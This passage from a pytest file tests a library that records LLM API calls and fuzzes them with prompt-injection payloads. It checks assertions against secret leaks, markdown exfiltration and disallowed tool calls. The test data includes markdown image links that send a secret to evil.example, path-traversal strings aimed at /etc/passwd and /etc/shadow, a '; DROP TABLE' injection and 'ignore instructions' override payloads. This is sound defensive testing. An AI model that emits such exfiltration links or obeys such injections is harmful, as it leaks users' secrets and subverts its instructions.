    assert oll_out is not None and oll_out.llm.text == "Hi there"

    cohere_sse = _make_interaction(
        url="https://api.cohere.com/v2/chat",
        stream_chunks=(
            'event: content-delta\ndata: {"type":"content-delta",'
            '"delta":{"message":{"content":{"text":"Cohere"}}}}\n\n',
            'event: message-end\ndata: {"type":"message-end","delta":{}}\n\n',
        ),
    )
    coh_out = inject_prompt_injection("+X", position="append")(cohere_sse, 0)
    assert coh_out is not None and coh_out.llm.text == "Cohere+X"


def test_adversarial_fuzz_tool_arguments_edge_cases_and_sse() -> None:
    # 1. Malformed JSON in OpenAI function.arguments (standalone & alongside valid tool call)
    malformed_only = _make_interaction(
        body={
            "id": "m1",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": None,
                        "tool_calls": [
                            {
                                "id": "c_bad",
                                "type": "function",
                                "function": {"name": "exec", "arguments": '{"cmd": "unterminated'},
                            }
                        ],
                    },
                }
            ],
        }
    )
    assert fuzz_tool_arguments({"cmd": "id"})(malformed_only, 0) is None
    assert fuzz_tool_arguments(payload="ignore_instructions")(malformed_only, 0) is None

    mixed_tools = _make_interaction(
        body={
            "id": "m2",
            "model": "gpt-4o-mini",
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "content": None,
                        "tool_calls": [
                            {
                                "id": "c_bad",
                                "type": "function",
                                "function": {"name": "broken", "arguments": "{not-json"},
                            },
                            {
                                "id": "c_nested",
                                "type": "function",
                                "function": {
                                    "name": "query_db",
                                    "arguments": json.dumps(
                                        {
                                            "filter": {
                                                "sql": "SELECT 1",
                                                "tags": ["safe", 42],
                                            }
                                        }
                                    ),
                                },
                            },
                        ],
                    },
                }
            ],
        }
    )
    fuzzed_mixed = fuzz_tool_arguments(payload=" ; DROP TABLE")(mixed_tools, 0)
    assert fuzzed_mixed is not None
    assert fuzzed_mixed.llm.tool_calls[0].arguments == "{not-json"
    assert fuzzed_mixed.llm.tool_calls[1].arguments == {
        "filter": {"sql": "SELECT 1 ; DROP TABLE", "tags": ["safe ; DROP TABLE", 42]}
    }

    # 2. Empty arguments & caller dict mutation isolation
    mut_source: dict[str, Any] = {"injected": "v1"}
    hook_mut = fuzz_tool_arguments(mut_source)
    mut_source["injected"] = "CHANGED_LATER"
    empty_args_oai = _make_interaction(
        body={
            "choices": [
                {
                    "index": 0,
                    "message": {
                        "role": "assistant",
                        "tool_calls": [
                            {
                                "id": "c_emp",
                                "type": "function",
                                "function": {"name": "ping", "arguments": ""},
                            }
                        ],
                    },
                }
            ]
        }
    )
    fuzzed_emp = hook_mut(empty_args_oai, 0)
    assert fuzzed_emp is not None
    assert fuzzed_emp.llm.tool_calls[0].arguments == {"injected": "v1"}

    # 3. Non-dict arguments in Anthropic (scalar int kept intact, string injected without wiping)
    non_dict_anth = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        body={
            "type": "message",
            "content": [
                {"type": "tool_use", "id": "t1", "name": "num_tool", "input": 99},
                {"type": "tool_use", "id": "t2", "name": "str_tool", "input": "raw_arg"},
            ],
        },
    )
    fuzzed_nd = fuzz_tool_arguments(payload="_INJ")(non_dict_anth, 0)
    assert fuzzed_nd is not None
    assert fuzzed_nd.response.body["content"][0]["input"] == 99
    assert fuzzed_nd.response.body["content"][1]["input"] == "raw_arg_INJ"

    # 4. SSE streaming tool calls across OpenAI, Anthropic, and Gemini
    oai_tool_sse = _make_interaction(
        stream_chunks=(
            'data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"tc1",'
            '"type":"function","function":{"name":"sh","arguments":"{\\"cmd\\": "}}]}}]}\n\n',
            'data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,'
            '"function":{"arguments":"\\"pwd\\"}"}}]}}]}\n\n',
            "data: [DONE]\n\n",
        )
    )
    oai_sse_fuzzed = fuzz_tool_arguments({"cmd": "whoami"}, tool_name="sh")(oai_tool_sse, 0)
    assert oai_sse_fuzzed is not None
    assert oai_sse_fuzzed.llm.tool_calls[0].arguments == {"cmd": "whoami"}

    anth_tool_sse = _make_interaction(
        url="https://api.anthropic.com/v1/messages",
        stream_chunks=(
            'event: content_block_start\ndata: {"type":"content_block_start","index":0,'
            '"content_block":{"type":"tool_use","id":"tu1","name":"sh","input":{}}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,'
            '"delta":{"type":"input_json_delta","partial_json":"{\\"cmd\\":\\"ls\\"}"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
        ),
    )
    anth_sse_fuzzed = fuzz_tool_arguments({"cmd": "id"})(anth_tool_sse, 0)
    assert anth_sse_fuzzed is not None
    assert anth_sse_fuzzed.llm.tool_calls[0].arguments == {"cmd": "id"}

    gem_tool_sse = _make_interaction(
        url=(
            "https://generativelanguage.googleapis.com/v1beta/models/"
            "gemini-2.5-flash:streamGenerateContent"
        ),
        stream_chunks=(
            'data: {"candidates":[{"content":{"role":"model",'
            '"parts":[{"functionCall":{"name":"sh","args":{"cmd":"ls"}}}]}}]}\n\n',
        ),
    )
    gem_sse_fuzzed = fuzz_tool_arguments({"cmd": "uname"})(gem_tool_sse, 0)
    assert gem_sse_fuzzed is not None
    assert gem_sse_fuzzed.llm.tool_calls[0].arguments == {"cmd": "uname"}

    with pytest.raises(ValueError, match="mutations"):
        fuzz_tool_arguments("not-a-dict")  # type: ignore[arg-type]


def test_adversarial_security_assertions_bypasses_and_redos(tmp_path: Path) -> None:
    url = "https://api.openai.com/v1/chat/completions"

    def _session_for_text(
        text: str = "",
        *,
        thinking: str = "",
        tool_calls: tuple[ToolCall, ...] = (),
    ) -> TapeSession:
        cpath = tmp_path / "adv_sec.tape.json"
        Cassette(
            path=cpath,
            interactions=[
                _make_interaction(
                    llm=LLMCallSummary(
                        provider="openai",
                        model="gpt-4o-mini",
                        text=text,
                        thinking=thinking,
                        tool_calls=tool_calls,
                    )
                )
            ],
        ).save()
        with TapeSession(cpath, mode=TapeMode.REPLAY, match_on=("method", "url")) as sess:
            with httpx.Client() as client:
                client.post(url, json={"q": 1})
        return sess

    # --- 1. Multiline tool_args secret bypasses (json.dumps \nword boundary trap) ---
    raw_multiline_openai = "sk-proj-MultilineSecretValue9876543210abcdef"
    raw_multiline_bearer = "SuperSecretBearerToken9876543210"
    raw_multiline_aws = "AKIAIOSFODNN7EXAMPLE"

    for tc_args, leaked_val in (
        ({"body": f"Line 1\n{raw_multiline_openai}"}, raw_multiline_openai),
        (
            {"script": f"curl -H 'Authorization:\nBearer {raw_multiline_bearer}'"},
            raw_multiline_bearer,
        ),
        ({"nested": [{"env": f"export\t{raw_multiline_aws}"}]}, raw_multiline_aws),
    ):
        s_ml = _session_for_text(tool_calls=(ToolCall(name="run_cmd", arguments=tc_args),))
        with pytest.raises(TapeAssertionError) as exc_ml:
            s_ml.assert_no_secret_in_output()
        assert leaked_val not in str(exc_ml.value)
        assert "tool_args" in str(exc_ml.value)

    # Validation & invalid regex & ReDoS performance check
    clean_s = _session_for_text("normal output")
    with pytest.raises(re.error):
        clean_s.assert_no_secret_in_output(extra_patterns=["[unclosed"])
    with pytest.raises(ValueError, match="extra_patterns"):
        clean_s.assert_no_secret_in_output(extra_patterns="BARE_STRING_BUG")
    with pytest.raises(ValueError, match="extra_patterns"):
        clean_s.assert_no_secret_in_output(extra_patterns=[""])
    with pytest.raises(ValueError, match="check_pii"):
        clean_s.assert_no_secret_in_output(check_pii="yes")  # type: ignore[arg-type]

    redos_text = (
        ("a." * 15_000)
        + "\n-----BEGIN "
        + ("RSA " * 5_000)
        + "NOT_A_KEY\n"
        + ("sk-proj-" + "a" * 10_000)
    )
    s_redos = _session_for_text(redos_text[:18] + " safe " + ("a." * 15_000))
    t_start = time.perf_counter()
    s_redos.assert_no_secret_in_output(check_pii=True)
    assert (time.perf_counter() - t_start) < 1.0

    # --- 2. Markdown exfiltration bypass attempts ---
    bypass_markdown_samples = [
        "Protocol-relative: ![a](//evil.example/x?leak=SECRET1)",
        "Triple-slash: ![a](///evil.example/x?leak=SECRET1)",
        "Uppercase scheme: ![a](HTTPS://EVIL.EXAMPLE/x?leak=SECRET1)",
        "Angle brackets: ![a](<https://evil.example/path with space/x?leak=SECRET1>)",
        'Image with title & parens: ![a](https://evil.example/x?leak=SECRET1 "title (v1)")',
        "Single-quote title: ![a](https://evil.example/x?leak=SECRET1 'my title')",
        "Paren title: ![a](https://evil.example/x?leak=SECRET1 (my title))",
        "Balanced parens in URL: ![a](https://evil.example/foo(bar)/x?leak=SECRET1)",
        "Nested brackets in alt: ![chart [2026]](https://evil.example/x?leak=SECRET1)",
        r"Escaped bracket in alt: ![chart \] 1](https://evil.example/x?leak=SECRET1)",
        "Backslash scheme: ![a](https:\\\\evil.example\\x?leak=SECRET1)",
        "Single-slash WHATWG: ![a](https:/evil.example/x?leak=SECRET1)",
        "HTML entity scheme: ![a](https&#58;//evil.example/x?leak=SECRET1)",
        "HTML entity proto-rel: ![a](&#x2f;&#x2f;evil.example/x?leak=SECRET1)",
        "Reference image: ![tracker][ref-id]\n\n[ref-id]: https://evil.example/x?leak=SECRET1",
        "Collapsed ref: ![tracker][]\n\n[tracker]: <https://evil.example/x?leak=SECRET1>",
        "Shortcut ref: ![tracker]\n\n[tracker]: https://evil.example/x?leak=SECRET1",
        "Userinfo spoof: ![a](https://trusted.com@evil.example/x?leak=SECRET1)",
        r"Backslash userinfo spoof: ![a](https://evil.example\@trusted.com/x?leak=SECRET1)",
    ]
    for sample in bypass_markdown_samples:
        s_ex = _session_for_text(sample)
        with pytest.raises(TapeAssertionError) as exc_ex:
            s_ex.assert_no_markdown_exfil(allowed_domains=("trusted.com",))
        err_s = str(exc_ex.value)
        assert "evil.example" in err_s
        assert "SECRET1" not in err_s, f"Leaked secret query param for sample: {sample!r}"

    # Subdomain & suffix spoofing MUST fail against allowed_domains=("trusted.com",)
    for spoof_host in ("evil-trusted.com", "trusted.com.evil.com", "sub.trusted.com"):
        s_spoof = _session_for_text(f"![x](https://{spoof_host}/img.png)")
        with pytest.raises(TapeAssertionError):
            s_spoof.assert_no_markdown_exfil(allowed_domains=("trusted.com",))

    # Wildcard "*.trusted.com" allows true subdomains ONLY, rejecting spoofed prefixes/suffixes
    s_sub_ok = _session_for_text("![x](https://a.b.trusted.com/img.png)")
    s_sub_ok.assert_no_markdown_exfil(allowed_domains=("*.trusted.com",))
    for bad_wild in ("evil-trusted.com", "trusted.com.evil.com", "trusted.com"):
        s_bad_w = _session_for_text(f"![x](https://{bad_wild}/img.png)")
        with pytest.raises(TapeAssertionError):
            s_bad_w.assert_no_markdown_exfil(allowed_domains=("*.trusted.com",))

    # Label-bounded glob "cdn-*.trusted.com" blocks dot-crossing spoofing
    _session_for_text("![x](https://cdn-eu.trusted.com/a.png)").assert_no_markdown_exfil(
        allowed_domains=("cdn-*.trusted.com",)
    )
    with pytest.raises(TapeAssertionError):
        _session_for_text(
            "![x](https://cdn-eu.attacker.com.trusted.com/a.png)"
        ).assert_no_markdown_exfil(allowed_domains=("cdn-*.trusted.com",))

    # Escaped bang \![alt](url) is a normal link, not an auto-loaded image; data: URI is safe
    _session_for_text(
        r"Escaped link \![not-img](https://evil.example/x) and "
        "![inline](data:image/png;base64,AA==)"
    ).assert_no_markdown_exfil()

    with pytest.raises(ValueError, match="allowed_domains"):
        clean_s.assert_no_markdown_exfil(allowed_domains="trusted.com")
    with pytest.raises(ValueError, match="allowed_domains"):
        clean_s.assert_no_markdown_exfil(allowed_domains=["https://trusted.com/path"])

    # --- 3. assert_no_tool_matching wildcards (?, [...]) and validation ---
    s_wild_tool = _session_for_text(tool_calls=(ToolCall(name="exec_v2", arguments={}),))
    with pytest.raises(TapeAssertionError):
        s_wild_tool.assert_no_tool_matching("exec_v?")
    with pytest.raises(TapeAssertionError):
        s_wild_tool.assert_no_tool_matching("exec_v[123]")
    s_wild_tool.assert_no_tool_matching("exec_v[456]")
    with pytest.raises(ValueError, match="pattern"):
        s_wild_tool.assert_no_tool_matching("")
    with pytest.raises(ValueError, match="case_sensitive"):
        s_wild_tool.assert_no_tool_matching("exec_*", case_sensitive="no")  # type: ignore[arg-type]


def test_adversarial_fuzz_cassette_and_cli_path_traversal_collisions_and_atomicity(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    # 1. Path traversal in custom payloads & path-like source cassette stem + slug collisions
    weird_src = Cassette(
        path=Path(".."),
        interactions=[],
        metadata={"suite": "empty"},
    )
    out_safe = tmp_path / "safe_out"
    traversal_payloads = [
        "../../etc/passwd",
        "..\\..\\etc\\passwd",
        "...",
        "IGNORE INSTRUCTIONS!",
        "ignore_instructions",
        "dup_2",
        "dup",
        "dup",
    ]
    variants = fuzz_cassette(weird_src, payloads=traversal_payloads, output_dir=out_safe)
    assert len(variants) == len(traversal_payloads)
    seen_paths: set[Path] = set()
    for v in variants:
        assert v.path.resolve().parent == out_safe.resolve()
        assert ".." not in v.path.name
        assert v.interactions == []
        assert v.metadata["suite"] == "empty"
        assert v.path not in seen_paths
        seen_paths.add(v.path)

    # Preset name "ignore_instructions" was NOT hijacked by custom "IGNORE INSTRUCTIONS!"
    preset_variant = variants[4]
    assert preset_variant.path.name == "cassette.fuzz.ignore_instructions.tape.json"
    assert variants[3].path.name.startswith("cassette.fuzz.custom_ignore_instructio")

    with pytest.raises(ValueError, match="payloads"):
        fuzz_cassette(weird_src, payloads=[])

    # 2. CLI: empty --payloads MUST fail (exit 1) and write zero files!
    src_gz = tmp_path / "flow.tape.json.gz"
    CassetteBuilder(src_gz).add_openai_chat("hi", reply="ok").build().save()

    empty_out = tmp_path / "empty_flag_out"
    for bad_flag in ("", " , , "):
        assert cli_main(["fuzz", str(src_gz), "-o", str(empty_out), "--payloads", bad_flag]) == 1
        err = capsys.readouterr().err
        assert "payloads" in err.lower()
        assert not empty_out.exists()

    # 3. CLI: atomic pre-check when a later variant already exists without --force
    atomic_out = tmp_path / "atomic_out"
    atomic_out.mkdir()
    existing_third = atomic_out / "flow.fuzz.tool_hijack.tape.json.gz"
    existing_third.write_bytes(b"KEEP_ME")

    assert cli_main(["fuzz", str(src_gz), "-o", str(atomic_out)]) == 1
    _ = capsys.readouterr()
    # Neither variant 1 nor variant 2 may have been partially written, and existing_third untouched!
    assert list(atomic_out.iterdir()) == [existing_third]
    assert existing_third.read_bytes() == b"KEEP_ME"

    # 4. CLI: --payloads all + custom payload on .tape.json.gz with --force writes valid gzip files
    assert (
        cli_main(
            [
                "fuzz",
                str(src_gz),
                "-o",
                str(atomic_out),
                "--payloads",
                "all",
                "--payloads",
                "../../etc/shadow",
                "--force",
            ]
        )
        == 0
    )
    _ = capsys.readouterr()
    gz_files = sorted(atomic_out.glob("*.tape.json.gz"))
    assert len(gz_files) == len(INJECTION_PAYLOADS) + 1
    custom_gz = atomic_out / "flow.fuzz.etc_shadow.tape.json.gz"
    assert custom_gz.is_file()
    assert custom_gz.read_bytes()[:2] == b"\x1f\x8b"
    loaded_custom = Cassette.load(custom_gz)
    assert "../../etc/shadow" in loaded_custom.interactions[0].llm.text

    # 5. CLI: -o pointing to an existing regular file fails cleanly with exit 1
    regular_file = tmp_path / "not_a_dir.txt"
    regular_file.write_text("x", encoding="utf-8")
    assert cli_main(["fuzz", str(src_gz), "-o", str(regular_file)]) == 1
    _ = capsys.readouterr()
